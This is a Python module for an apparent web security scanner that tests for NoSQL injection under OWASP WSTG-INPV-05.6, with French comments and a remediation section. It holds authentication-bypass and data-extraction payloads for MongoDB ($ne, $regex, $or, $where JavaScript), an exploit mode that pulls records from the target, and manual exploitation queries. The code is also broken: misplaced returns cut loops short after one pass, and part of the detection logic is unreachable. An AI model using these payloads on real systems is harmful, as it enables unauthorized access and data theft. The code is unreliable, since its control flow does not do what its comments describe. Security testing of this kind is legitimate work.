# modules/inpv/inpv_05_nosql.py
"""
WSTG-INPV-05.6: Testing for NoSQL Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import json
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_05_NOSQL(BaseModule):
    """
    Module de test pour les injections NoSQL (MongoDB, etc.)
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "NoSQL Injection"
        self.wstg_id = "WSTG-INPV-05.6"
        self.description = "Test for NoSQL injection vulnerabilities"

        # Payloads par type
        self.payloads = {
        'mongodb': load_payloads('nosql_mongodb.txt'),
        'couchdb': load_payloads('nosql_couchdb.txt'),
        'general': load_payloads('nosql_general.txt')
        }

        # Opérateurs NoSQL
        self.operators = [
        '$ne', '$gt', '$lt', '$gte', '$lte',
        '$in', '$nin', '$or', '$and', '$not',
        '$regex', '$exists', '$type', '$mod'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections NoSQL
        """
        self.logger.info(f" Scan NoSQL Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée JSON
            entry_points = await self._find_json_endpoints()

            # 2. Tester avec des payloads d'opérateurs
            for point in entry_points:
                await self._test_nosql(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Extraction de données
        """
        self.logger.info(f" Exploitation NoSQL sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter d'extraire des données
            data = await self._extract_data(vuln)
            if data:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 9.0
                vuln.extracted_data = data
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_json_endpoints(self) -> List[Dict]:
        """
        Trouve les endpoints qui acceptent du JSON
        """
        endpoints = []

        # Endpoints communs d'API
        api_paths = ['/api', '/graphql', '/data', '/rest', '/v1', '/query']

        for path in api_paths:
            url = urllib.parse.urljoin(self.target, path)

            try:
                # Tester avec Content-Type: application/json
                headers = {'Content-Type': 'application/json'}
                test_data = json.dumps({'test': 'value'})

                response, status, headers = await self.http.post(
                url,
                data=test_data,
                headers=headers
                )

                if status != 404:
                    endpoints.append({
                    'url': url,
                    'method': 'POST',
                    'type': 'json'
                    })

            except Exception as e:
                continue

            return endpoints

    async def _test_nosql(self, point: Dict):
        """
        Teste un endpoint pour NoSQL injection
        """
        url = point['url']

        # Tests avec différents opérateurs
        test_cases = [
        {'username': {'$ne': None}, 'password': {'$ne': None}},
        {'$or': [{'username': 'admin'}, {'password': {'$regex': '^.*'}}]},
        {'username': 'admin', 'password': {'$gt': ''}},
        {'username': {'$in': ['admin', 'root']}},
        {'username': {'$regex': '^admin'}},
        {'$where': 'this.password.length > 0'}
        ]

        for test_case in test_cases:
            try:
                headers = {'Content-Type': 'application/json'}
                response, status, headers = await self.http.post(
                url,
                data=json.dumps(test_case),
                headers=headers
                )

                # Analyser la réponse
                if self._is_vulnerable(response, test_case):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="NoSQL Injection",
                    description=f"Endpoint {url} vulnerable to NoSQL injection",
                    severity=Severity.HIGH,
                    cvss=8.0,
                    url=url,
                    payload=json.dumps(test_case),
                    evidence=response[:200],
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection",
                    "https://portswigger.net/web-security/nosql-injection"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception as e:
                continue

    def _is_vulnerable(self, response: str, test_case: Dict) -> bool:
        """
        Vérifie si la réponse indique une vulnérabilité
        """
        # Vérifier les erreurs
        error_indicators = [
        'MongoError',
        'CastError',
        'Cast to ObjectId failed',
        'unknown operator',
        'Can\'t canonicalize query'
        ]

        for indicator in error_indicators:
            if indicator in response:
                return True

                # Vérifier si on a contourné l'auth
                success_indicators = [
                '"success":true',
                '"status":"success"',
                '"authenticated":true',
                '"token"',
                '"loggedIn":true'
                ]

                for indicator in success_indicators:
                    if indicator in response:
                        # Vérifier que ce n'est pas un faux positif
                        if 'test_case' in response:
                            return False
                            return True

                            return False

    async def _extract_data(self, vuln: Vulnerability) -> Optional[Dict]:
        """
        Tente d'extraire des données via NoSQL injection
        """
        url = vuln.url

        # Payloads d'extraction
        extraction_payloads = [
        {'$or': [{'username': 'admin'}, {'username': {'$regex': '^.*'}}]},
        {'username': {'$regex': '^.*'}, 'password': {'$regex': '^.*'}},
        {'$where': 'this.password.match(/.*/)'}
        ]

        for payload in extraction_payloads:
            try:
                headers = {'Content-Type': 'application/json'}
                response, status, headers = await self.http.post(
                url,
                data=json.dumps(payload),
                headers=headers
                )

                # Essayer de parser le JSON
                try:
                    data = json.loads(response)
                    if isinstance(data, list) and len(data) > 0:
                        return data[:5] # Retourner les 5 premiers résultats
                except:
                    pass

            except Exception as e:
                continue

            return None

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle NoSQL Injection",
        'steps': [
        "1. Utilisez Burp Suite ou un outil similaire",
        "2. Capturez une requête JSON",
        "3. Modifiez les valeurs avec des opérateurs NoSQL:",
        " {\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}",
        " {\"$or\": [{\"username\": \"admin\"}, {\"password\": {\"$regex\": \"^.*\"}}]}",
        " {\"username\": {\"$regex\": \"^admin\"}}",
        "4. Observez les réponses",
        "5. Si vous obtenez des données sans authentification, la vulnérabilité est confirmée"
        ],
        'mongodb_specific': """
        // Contournement d'authentification
        db.users.find({username: {$ne: null}, password: {$ne: null}})

        // Extraction de données
        db.users.find({$or: [{username: 'admin'}, {username: {$regex: '^.*'}}]})

        // Injection JavaScript
        db.users.find({$where: 'this.password.match(/^.{5}.*/)'})
        """,
        'risk': "Contournement d'authentification, extraction de données, RCE possible",
        'impact': "Accès non autorisé, fuite de données, exécution de code"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections NoSQL:

        1. Validation des entrées:
        - Rejeter les clés commençant par '$' (opérateurs)
        - Utiliser une liste blanche des champs autorisés
        - Valider les types de données

        2. Requêtes paramétrées:
        - Utiliser les ORM/ODM qui échappent automatiquement
        - MongoDB: utiliser les filtres avec validation stricte

        3. Principe du moindre privilège:
        - Compte de base de données avec droits limités
        - Pas d'accès aux commandes système

        4. Échappement:
        - Échapper les caractères spéciaux
        - Convertir les entrées utilisateur en types sûrs

        5. WAF/Règles:
        - Bloquer les requêtes contenant des opérateurs NoSQL
        - Rate limiting sur les endpoints sensibles
        """